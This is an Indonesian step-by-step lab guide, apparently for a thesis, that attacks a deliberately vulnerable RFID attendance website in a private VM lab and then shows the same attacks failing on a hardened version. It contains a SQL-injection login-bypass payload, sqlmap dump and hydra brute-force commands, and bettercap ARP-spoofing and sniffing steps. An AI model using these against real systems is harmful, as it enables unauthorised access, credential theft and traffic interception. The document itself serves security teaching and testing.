# Panduan Langkah demi Langkah
# Uji Keamanan Sistem Absensi RFID (SQL Injection, Brute Force, ARP Spoofing)

> Tulisan ini dibuat supaya bisa diikuti **berurutan dari atas ke bawah**,
> seperti resep masakan. Jangan loncat-loncat. Kalau ada langkah yang
> hasilnya tidak sesuai dengan yang ditulis "Yang harus muncul", **berhenti
> dulu**, cek lagi langkah sebelumnya, baru lanjut.

> ⚠️ Semua langkah ini **hanya boleh dilakukan di laptop/VM milik sendiri**,
> di jaringan rumah/lab pribadi. Jangan dicoba ke WiFi kampus, kantor, atau
> jaringan orang lain.

---

## BAGIAN 0 — Apa saja yang Anda butuhkan

Sebelum mulai, siapkan dulu:

1. **1 laptop** (boleh cuma satu laptop, nanti kita buat 2 "komputer virtual"
   di dalamnya pakai VirtualBox).
2. **VirtualBox** — download gratis di https://www.virtualbox.org
3. **ISO Kali Linux** — download gratis di https://www.kali.org/get-kali/
   (pilih "Virtual Machines" kalau mau yang sudah jadi, lebih gampang).
4. File `absen_rfid_rentan.zip` (sudah saya buatkan sebelumnya).
5. File `absen_rfid_aman.zip` (punya Anda sendiri, project yang sudah aman).
6. (Opsional) ESP32 + RFID RC522 fisik — **tidak wajib**. Semua langkah SQL
   Injection dan Brute Force bisa dicoba 100% tanpa hardware. Untuk ARP
   Spoofing, kalau tidak ada ESP32 fisik, kita akan pura-pura jadi ESP32
   pakai `curl` dari komputer lain.

### Konsep dasar yang perlu Anda pahami dulu (1 menit baca)

Kita akan buat **2 komputer virtual**:

- **Komputer 1 = "Server"** → ini yang menjalankan website absensi
  (pakai XAMPP). Anggap ini laptop sekolah/kantor yang biasa dipakai admin.
- **Komputer 2 = "Kali Linux"** → ini yang berperan sebagai **penyerang**.
  Dari sinilah semua perintah "menyerang" dijalankan.

Keduanya harus bisa saling ping (nyambung satu jaringan). Itu saja intinya.

---

## BAGIAN 1 — Siapkan Komputer "Server" (tempat website absensi jalan)

### Langkah 1.1 — Install XAMPP

1. Download XAMPP di https://www.apachefriends.org (pilih versi PHP 8.x).
2. Install seperti install software biasa (Next, Next, Finish).
3. Buka **XAMPP Control Panel**, klik **Start** pada baris **Apache** dan
   **MySQL**.
4. **Yang harus muncul**: tulisan "Apache" dan "MySQL" berubah warna hijau
   dan ada tulisan "Running".

<img width="666" height="433" alt="**[FOTO 1]** — Screenshot XAMPP Control Panel dengan Apache & MySQL hijau." src="https://github.com/user-attachments/assets/79aa46f9-2af8-4450-b778-8021af0d48a7" />

### Langkah 1.2 — Cari tahu alamat IP komputer Server

1. Buka Command Prompt (tekan tombol Windows, ketik `cmd`, Enter).
2. Ketik:
   ```
   ipconfig
   ```
3. Cari baris **IPv4 Address**, contoh: `192.168.1.5`. **Catat angka ini**,
   kita akan pakai terus sebagai "IP Server" di seluruh panduan ini.

<img width="1113" height="621" alt="**[FOTO 2]** — Screenshot hasil `ipconfig` dengan IPv4 Address terlihat." src="https://github.com/user-attachments/assets/5a237519-e977-4c75-8263-5f7e2865ed8b" />

> Dari sini sampai akhir panduan, setiap kali saya tulis `IP_SERVER`,
> gantilah dengan angka IP yang Anda catat tadi. Contoh: kalau IP Anda
> `192.168.1.5`, maka perintah `http://IP_SERVER/` berarti
> `http://192.168.1.5/`.

### Langkah 1.3 — Pasang website BASELINE (versi sengaja tidak aman)

1. Extract (unzip) `absen_rfid_rentan.zip`.
2. Di dalamnya ada folder `absen_rfid_rentan`. **Copy seluruh folder ini**.
3. Buka folder instalasi XAMPP, masuk ke folder `htdocs`
   (contoh: `C:\xampp\htdocs`).
4. **Paste** folder `absen_rfid_rentan` di dalam `htdocs`.

### Langkah 1.4 — Buat database untuk baseline

1. Buka browser, ketik: `http://localhost/phpmyadmin`
2. Klik menu **SQL** di bagian atas.
3. Buka file `schema.sql` (ada di dalam folder `absen_rfid_rentan`) pakai
   Notepad, **copy semua isinya**.
4. **Paste** ke kotak SQL di phpMyAdmin tadi, lalu klik tombol **Go** /
   **Kirim**.
5. **Yang harus muncul**: pesan hijau "Query berhasil dijalankan" dan di
   panel kiri muncul database baru bernama `rfid_absen_rentan`.

<img width="1913" height="1199" alt="**[FOTO 3]** — Screenshot phpMyAdmin setelah database berhasil dibuat." src="https://github.com/user-attachments/assets/6c5f1de4-7f8d-421b-b77a-3f6f1b05ff16" />

### Langkah 1.5 — Tes website baseline

1. Buka browser, ketik: `http://localhost/absen_rfid_rentan/`
2. **Yang harus muncul**: halaman login merah bertuliskan "Absen RFID
   [BASELINE - TIDAK AMAN]".
3. Login pakai **Username**: `admin` dan **Password**: `admin123`.
4. **Yang harus muncul**: masuk ke halaman Dashboard.

📸 **[FOTO 4]** — Screenshot halaman Dashboard setelah login berhasil.

Kalau sampai sini semua lancar, **Komputer Server sudah siap**. Lanjut ke
Bagian 2.

---

## BAGIAN 2 — Siapkan Komputer "Kali Linux" (penyerang)

### Langkah 2.1 — Install VirtualBox

1. Download & install VirtualBox dari https://www.virtualbox.org
2. Buka VirtualBox setelah selesai install.

### Langkah 2.2 — Import Kali Linux ke VirtualBox

1. Extract file Kali Linux yang sudah di-download (biasanya format `.ova`
   atau `.7z`).
2. Di VirtualBox, klik menu **File → Import Appliance**, pilih file
   `.ova` Kali Linux tadi.
3. Klik **Next** → **Finish**, tunggu proses import selesai.

### Langkah 2.3 — Atur jaringan supaya Kali & Server satu jaringan

Ini bagian **paling penting** — kalau salah di sini, semua serangan tidak
akan jalan karena Kali tidak bisa "melihat" Server.

1. Di VirtualBox, klik kanan mesin Kali Linux → **Settings**.
2. Klik tab **Network**.
3. Di **Adapter 1**, ubah "Attached to" menjadi **Bridged Adapter**.
4. Di bagian "Name", pilih kartu jaringan/WiFi yang **sama** dengan yang
   dipakai laptop Server Anda tadi untuk terhubung ke jaringan.
5. Klik **OK**.

> **Catatan**: "Bridged Adapter" artinya Kali Linux akan dapat IP sendiri
> di jaringan WiFi/LAN yang sama persis dengan laptop Server. Kalau Anda
> hanya punya 1 laptop, berarti laptop fisik Anda = Server, dan Kali Linux
> = VM di dalamnya, tapi keduanya harus terhubung ke WiFi/router yang sama.

📸 **[FOTO 5]** — Screenshot Settings → Network dengan "Bridged Adapter"
terpilih.

### Langkah 2.4 — Nyalakan Kali Linux & cek IP-nya

1. Klik **Start** untuk menyalakan VM Kali Linux.
2. Login (username default biasanya `kali`, password `kali`).
3. Buka **Terminal** (ikon kotak hitam di taskbar).
4. Ketik:
   ```
   ip a
   ```
5. Cari baris yang ada tulisan `inet 192.168.x.x` (bukan yang `127.0.0.1`).
   **Catat IP ini**, sebut saja `IP_KALI`.

📸 **[FOTO 6]** — Screenshot terminal Kali menampilkan hasil `ip a`.

### Langkah 2.5 — Tes apakah Kali bisa "melihat" Server

Di terminal Kali, ketik (ganti `IP_SERVER` dengan IP dari Langkah 1.2):

```bash
ping IP_SERVER
```

**Yang harus muncul**: balasan `64 bytes from IP_SERVER...` berulang kali.
Tekan `Ctrl+C` untuk berhenti.

📸 **[FOTO 7]** — Screenshot hasil `ping` berhasil (ada balasan, bukan
"Request timeout").

> ❌ Kalau hasilnya "Request timeout" atau "Destination unreachable",
> **jangan lanjut dulu**. Kemungkinan penyebab: (a) Adapter belum
> "Bridged" dengan benar (ulangi Langkah 2.3), (b) Firewall Windows di
> laptop Server memblokir ping — matikan sementara Windows Firewall untuk
> keperluan lab ini.

Kalau `ping` sudah berhasil, **Kali Linux sudah siap menyerang**. Lanjut
ke Bagian 3.

---

## BAGIAN 3 — SERANGAN 1: SQL Injection (langkah demi langkah)

Tujuan: masuk ke dashboard admin **tanpa tahu password aslinya**.

### Langkah 3.1 — Coba manual lewat browser dulu (paling gampang dipahami)

1. Di komputer mana saja (boleh Kali, boleh laptop lain), buka browser.
2. Ketik: `http://IP_SERVER/absen_rfid_rentan/`
3. Di kolom **Username**, ketik persis ini:
   ```
   admin' -- 
   ```
   (ada spasi setelah tanda `--`)
4. Di kolom **Password**, ketik apa saja, bebas, misalnya `asal123`.
5. Klik tombol **Masuk**.

**Yang harus muncul**: Anda **langsung masuk ke Dashboard**, padahal
password yang Anda ketik salah/asal.

📸 **[FOTO 8]** — Screenshot form login diisi payload di atas, lalu
screenshot hasil berhasil masuk Dashboard.

**Kenapa ini bisa terjadi?** Website menyusun perintah ke database dengan
cara menggabung teks mentah-mentah seperti ini:
```
SELECT * FROM admin WHERE username = 'admin' -- ' AND password = 'asal123'
```
Tanda `--` di SQL artinya "abaikan semua tulisan setelah ini (komentar)".
Jadi bagian pengecekan password-nya **dibuang total**, dan hanya tersisa
"cari admin yang username-nya admin" — selalu ketemu, selalu berhasil
login.

### Langkah 3.2 — Coba otomatis pakai tools `sqlmap` (dari Kali Linux)

Sekarang kita pakai Kali Linux, supaya terlihat seperti serangan
"beneran" dengan tools standar.

1. Buka Terminal di Kali Linux.
2. Ketik perintah ini (ganti `IP_SERVER`):
   ```bash
   sqlmap -u "http://IP_SERVER/absen_rfid_rentan/index.php" --data="user=admin&pass=admin&login=1" --batch
   ```
3. Tekan Enter, lalu **tunggu** (biasanya 1–3 menit). `sqlmap` akan
   mencoba banyak sekali variasi payload secara otomatis.
4. **Yang harus muncul** di layar: tulisan seperti
   `Parameter: user (POST)` dan `Type: boolean-based blind` /
   `Type: UNION query` — ini artinya `sqlmap` **berhasil menemukan** bahwa
   kolom `user` bisa disuntik SQL.

📸 **[FOTO 9]** — Screenshot output `sqlmap` yang menunjukkan parameter
`user` rentan (ada tulisan "is vulnerable").

### Langkah 3.3 — Ambil isi tabel `admin` (bukti dampak nyata)

Masih di terminal Kali, ketik:

```bash
sqlmap -u "http://IP_SERVER/absen_rfid_rentan/index.php" --data="user=admin&pass=admin&login=1" -D rfid_absen_rentan -T admin --dump --batch
```

**Yang harus muncul**: tabel kecil di terminal menampilkan `id`,
`username`, `password` — isinya `admin` dan `admin123` **terbaca jelas**,
karena password di baseline memang disimpan polos (bukan di-hash).

📸 **[FOTO 10]** — Screenshot hasil `--dump` menampilkan username &
password.

✅ **Serangan 1 (SQL Injection) selesai dibuktikan.** Lanjut ke Bagian 4.

---

## BAGIAN 4 — SERANGAN 2: Brute Force (langkah demi langkah)

Tujuan: menebak password login dengan mencoba ribuan kombinasi secara
otomatis dan cepat.

### Langkah 4.1 — Siapkan daftar kata sandi untuk dicoba

Kali Linux sudah punya daftar password siap pakai bernama `rockyou.txt`.
Di terminal Kali, ketik:

```bash
ls /usr/share/wordlists/
```

Kalau ada file `rockyou.txt.gz` (masih terkompres), ekstrak dulu:

```bash
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

### Langkah 4.2 — Jalankan `hydra` untuk menebak password

Ketik perintah ini di terminal Kali (ganti `IP_SERVER`):

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt IP_SERVER http-post-form "/absen_rfid_rentan/index.php:user=^USER^&pass=^PASS^&login=1:Username atau password salah" -t 4 -V
```

Penjelasan tiap bagian perintah (supaya Anda paham, bukan cuma copy-paste):
- `-l admin` → username yang mau dicoba sudah pasti `admin`.
- `-P /usr/share/wordlists/rockyou.txt` → daftar password yang dicoba satu-satu.
- `http-post-form "...` → bentuk form login yang mau diserang, dan
  tulisan `Username atau password salah` adalah tanda "gagal login" yang
  Hydra cari di tiap percobaan.
- `-t 4` → coba 4 password sekaligus secara bersamaan (biar lebih cepat).

**Yang harus muncul**: setelah beberapa saat, ada baris berwarna hijau
bertuliskan kurang lebih:
```
[80][http-post-form] host: 192.168.x.x   login: admin   password: admin123
```

📸 **[FOTO 11]** — Screenshot `hydra` menemukan password `admin123`.

**Kenapa ini bisa terjadi?** Website baseline **tidak membatasi** jumlah
percobaan login sama sekali. Coba salah 1x, 10x, 1000x — semuanya
diizinkan tanpa jeda dan tanpa pemblokiran.

✅ **Serangan 2 (Brute Force) selesai dibuktikan.** Lanjut ke Bagian 5.

---

## BAGIAN 5 — SERANGAN 3: ARP Spoofing / Penyadapan (langkah demi langkah)

Tujuan: membuktikan bahwa data yang dikirim ESP32 ke server (atau
komputer lain yang berpura-pura jadi ESP32) bisa **dibaca** dan **dipakai
ulang** oleh orang lain di jaringan yang sama.

> Kalau Anda punya ESP32 fisik: nyalakan dulu, pastikan sudah konek ke
> WiFi yang sama dan bisa kirim data absen (coba tap kartu RFID, lihat
> dashboard ter-update). Kalau tidak punya ESP32, lewati bagian ini dan
> langsung ke **Langkah 5.4** (kita akan pura-pura jadi ESP32 pakai `curl`).

### Langkah 5.1 — Siapkan 2 jendela terminal di Kali

Buka 2 jendela Terminal terpisah di Kali Linux (klik ikon terminal 2x).

### Langkah 5.2 — Aktifkan "penerus paket" (IP forwarding)

Di **Terminal 1**, ketik:

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

Tidak ada output khusus, itu normal — artinya berhasil diaktifkan.

### Langkah 5.3 — Jalankan penyadapan dengan `bettercap`

Di **Terminal 1**, ketik:

```bash
sudo bettercap -iface eth0
```

(Kalau nama kartu jaringan Kali bukan `eth0`, lihat nama yang benar dari
hasil `ip a` di Langkah 2.4, biasanya `eth0` atau `wlan0`.)

**Yang harus muncul**: masuk ke mode interaktif `bettercap`, ditandai
prompt `» `. Sekarang ketik perintah-perintah ini satu per satu (Enter
tiap selesai satu baris):

```
set arp.spoof.fullduplex true
set arp.spoof.targets IP_SERVER
arp.spoof on
net.sniff on
```

📸 **[FOTO 12]** — Screenshot `bettercap` berjalan dengan `arp.spoof on`
dan `net.sniff on` aktif.

### Langkah 5.4 — Kirim data "absen" (pura-pura jadi ESP32)

Buka **Terminal 2** (jangan ganggu Terminal 1 yang sedang menyadap), lalu
ketik (ganti `IP_SERVER`):

```bash
curl "http://IP_SERVER/absen_rfid_rentan/api.php" --data "uid=AABBCCDD&api_key=1234"
```

**Yang harus muncul**: balasan teks seperti `TIDAK_DIKENAL|Belum
Terdaftar|AABBCCDD` (wajar, karena UID `AABBCCDD` memang belum terdaftar
di database — yang penting di sini bukan hasilnya, tapi **apakah
Terminal 1 berhasil menangkap datanya**).

### Langkah 5.5 — Lihat hasil sadapan di Terminal 1

Kembali ke **Terminal 1** (yang menjalankan `bettercap`), perhatikan log
yang muncul. **Yang harus muncul**: baris log menampilkan isi request
HTTP tadi, termasuk tulisan `uid=AABBCCDD&api_key=1234` **secara polos,
bisa dibaca langsung** — padahal `curl` di Langkah 5.4 dijalankan dari
Terminal 2 yang "seharusnya" terpisah.

📸 **[FOTO 13]** — Screenshot log `bettercap` menampilkan
`uid=AABBCCDD&api_key=1234` dalam bentuk teks biasa (tidak terenkripsi).

**Kenapa ini bisa terjadi?** Karena website baseline memakai `http://`
biasa (bukan `https://`), seluruh isi data yang lewat jaringan **tidak
dienkripsi**, jadi siapa pun yang berhasil menyadap jalur jaringan (lewat
ARP Spoofing tadi) bisa membaca isinya persis seperti yang dikirim.

### Langkah 5.6 — Buktikan data sadapan bisa "diputar ulang" (replay)

Sekarang di Terminal 2, ketik ulang **persis** perintah `curl` yang sama
seolah-olah Anda adalah "penyerang" yang sebelumnya cuma menyadap, bukan
tahu datanya langsung:

```bash
curl "http://IP_SERVER/absen_rfid_rentan/api.php" --data "uid=AABBCCDD&api_key=1234"
```

**Yang harus muncul**: server tetap memproses permintaan ini dengan
normal, berkali-kali, tanpa ada yang menolak — padahal ini cuma "data
lama yang diputar ulang", bukan permintaan baru dari ESP32 asli.

📸 **[FOTO 14]** — Screenshot `curl` yang sama dijalankan 2x, keduanya
sama-sama diterima server tanpa penolakan.

Setelah selesai, matikan `bettercap` dengan menekan `Ctrl+C` di Terminal 1,
lalu matikan IP forwarding:

```bash
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward
```

✅ **Serangan 3 (ARP Spoofing/Sniffing + Replay) selesai dibuktikan.**

---

## BAGIAN 6 — Pasang sistem yang SUDAH AMAN (untuk perbandingan)

Sekarang kita ganti targetnya dengan `absen_rfid_aman.zip` (punya Anda),
dan ulangi semua serangan di atas untuk membuktikan serangan itu **gagal**.

### Langkah 6.1 — Pasang website aman

1. Extract `absen_rfid_aman.zip`.
2. Copy folder `absen_rfid_aman` ke `htdocs` (sama seperti Langkah 1.3).
3. Buka file `secrets.example.php` di dalamnya, **copy jadi file baru**
   bernama `secrets.php` di folder yang sama.
4. Buka `secrets.php`, isi:
   - `DB_PASS` → buat password baru untuk database.
   - Buat hash password admin dengan menjalankan di Command Prompt:
     ```
     php -r "echo password_hash('PasswordKuatAnda123', PASSWORD_DEFAULT);"
     ```
     Copy hasilnya (teks panjang diawali `$2y$...`) ke `ADMIN_PASS_HASH`.
   - Buat secret device dengan menjalankan:
     ```
     openssl rand -hex 32
     ```
     Copy hasilnya ke bagian `DEVICES['ESP32-01']`.

### Langkah 6.2 — Buat database untuk versi aman

1. Buka `schema.sql` di dalam folder `absen_rfid_aman`.
2. Ganti tulisan `GANTI_PASSWORD_DB_KUAT` dengan password yang sama
   dengan `DB_PASS` di Langkah 6.1.
3. Buka `http://localhost/phpmyadmin`, klik **SQL**, paste isi file, klik
   **Go**.

**Yang harus muncul**: database baru bernama `rfid_absen` berhasil dibuat.

### Langkah 6.3 — Tes website aman

1. Buka `http://IP_SERVER/absen_rfid_aman/`
2. Login pakai username admin dan password yang Anda buat hash-nya tadi.

**Yang harus muncul**: masuk ke Dashboard versi hardened (ada menu
tambahan "Log Keamanan").

📸 **[FOTO 15]** — Screenshot Dashboard versi aman, menu "Log Keamanan"
terlihat di navigasi atas.

---

## BAGIAN 7 — Uji Ulang Semua Serangan ke Sistem yang Sudah Aman

### Langkah 7.1 — Ulangi SQL Injection

1. Di `http://IP_SERVER/absen_rfid_aman/`, coba isi Username dengan
   `admin' -- ` lagi (payload yang sama seperti Langkah 3.1).

**Yang harus muncul**: **GAGAL login**, muncul pesan "Username atau
password salah" seperti biasa (bukan masuk otomatis).

📸 **[FOTO 16]** — Screenshot payload yang sama dicoba, tapi tetap gagal.

### Langkah 7.2 — Ulangi Brute Force

Coba login salah berkali-kali (boleh manual klik berulang, atau pakai
Hydra seperti Langkah 4.2, sesuaikan URL ke `absen_rfid_aman`).

**Yang harus muncul**: setelah beberapa kali gagal (sekitar 5x), muncul
pesan **"Terlalu banyak percobaan gagal. Coba lagi dalam ... detik."**

📸 **[FOTO 17]** — Screenshot pesan penguncian setelah beberapa kali gagal.

Lalu buka menu **Log Keamanan** di dashboard (setelah berhasil login).
**Yang harus muncul**: catatan `login_gagal` dan `login_terkunci` tercatat
di sana, lengkap dengan waktu dan IP.

📸 **[FOTO 18]** — Screenshot halaman Log Keamanan menampilkan catatan
percobaan gagal.

### Langkah 7.3 — Ulangi Penyadapan (ARP Spoofing)

Ulangi Langkah 5.2–5.5, tapi kali ini kirim `curl` ke
`https://IP_SERVER/absen_rfid_aman/api.php` (perhatikan: **https**, bukan
http). Kalau belum ada sertifikat HTTPS di server lab, boleh pakai
`curl -k` untuk tetap mencoba.

**Yang harus muncul** di log `bettercap`: isi data yang tersadap sekarang
hanya berupa tulisan acak terenkripsi (`Application Data` / TLS), **bukan**
lagi tulisan `uid=...&api_key=...` yang bisa dibaca langsung seperti di
Langkah 5.5.

📸 **[FOTO 19]** — Screenshot log `bettercap` kali ini hanya menampilkan
data terenkripsi, tidak terbaca.

✅ Sampai sini Anda sudah punya **bukti lengkap**: serangan berhasil di
sistem lama (baseline), dan gagal di sistem baru (hardened). Ini jadi
bahan utama Bab Hasil & Pembahasan di paper/skripsi Anda.

---

## BAGIAN 8 — Checklist Semua Foto yang Dibutuhkan

Centang satu per satu setelah Anda ambil screenshot-nya:

- [ ] FOTO 1 — XAMPP Apache & MySQL running
- [ ] FOTO 2 — hasil `ipconfig` (IP Server)
- [ ] FOTO 3 — database `rfid_absen_rentan` berhasil dibuat
- [ ] FOTO 4 — login baseline berhasil (user/pass benar)
- [ ] FOTO 5 — VirtualBox Network Settings "Bridged Adapter"
- [ ] FOTO 6 — hasil `ip a` di Kali (IP Kali)
- [ ] FOTO 7 — hasil `ping` Kali ke Server berhasil
- [ ] FOTO 8 — SQLi manual: payload + berhasil masuk dashboard
- [ ] FOTO 9 — `sqlmap` menemukan parameter rentan
- [ ] FOTO 10 — `sqlmap --dump` menampilkan isi tabel admin
- [ ] FOTO 11 — `hydra` menemukan password
- [ ] FOTO 12 — `bettercap` aktif (`arp.spoof on`, `net.sniff on`)
- [ ] FOTO 13 — log `bettercap` menampilkan `uid`+`api_key` polos
- [ ] FOTO 14 — replay `curl` diterima 2x
- [ ] FOTO 15 — dashboard versi aman + menu Log Keamanan
- [ ] FOTO 16 — SQLi gagal di versi aman
- [ ] FOTO 17 — pesan lockout brute force di versi aman
- [ ] FOTO 18 — Log Keamanan mencatat percobaan gagal
- [ ] FOTO 19 — log `bettercap` hanya data terenkripsi di versi aman

---

## BAGIAN 9 — Cara Mengisi Rumusan Masalah & Tujuan Penelitian

Setelah semua foto di atas berhasil diambil, Anda tinggal isi bagian
laporan seperti ini (tinggal sesuaikan kata-katanya):

**Rumusan masalah** (tulis 3, sesuai 3 serangan di atas):
1. Bagaimana celah SQL Injection pada form login dapat dimanfaatkan untuk
   masuk ke sistem tanpa kredensial yang sah? *(dijawab dengan hasil
   Bagian 3)*
2. Bagaimana ketiadaan pembatasan percobaan login membuat sistem rentan
   terhadap serangan brute force? *(dijawab dengan hasil Bagian 4)*
3. Bagaimana komunikasi tanpa enkripsi antara perangkat dan server dapat
   disadap dan disalahgunakan melalui teknik ARP Spoofing? *(dijawab
   dengan hasil Bagian 5)*

**Tujuan penelitian** (tulis 2):
1. Membuktikan keberhasilan ketiga jenis serangan pada sistem yang belum
   memiliki mekanisme keamanan (baseline).
2. Merancang dan menguji mitigasi (prepared statement, rate limiting,
   HTTPS+HMAC+nonce) serta membuktikan efektivitasnya lewat pengujian
   ulang pada sistem yang sudah dimitigasi.

**Kesimpulan** (tulis sesuai hasil foto Anda, contoh pola kalimat):
> "Berdasarkan pengujian, sistem baseline terbukti berhasil ditembus
> melalui SQL Injection (Bagian 3), Brute Force (Bagian 4), dan ARP
> Spoofing (Bagian 5). Setelah diterapkan mitigasi berupa prepared
> statement, rate limiting, dan HTTPS+HMAC, ketiga serangan yang sama
> terbukti gagal (Bagian 7), yang menunjukkan bahwa mitigasi yang
> diterapkan efektif menutup celah keamanan tersebut."

---

Kalau ada satu langkah spesifik yang masih macet atau errornya beda dari
yang ditulis "Yang harus muncul" di atas, kirim saja screenshot error-nya
— akan lebih mudah dibantu kalau tahu persis berhenti di langkah berapa.
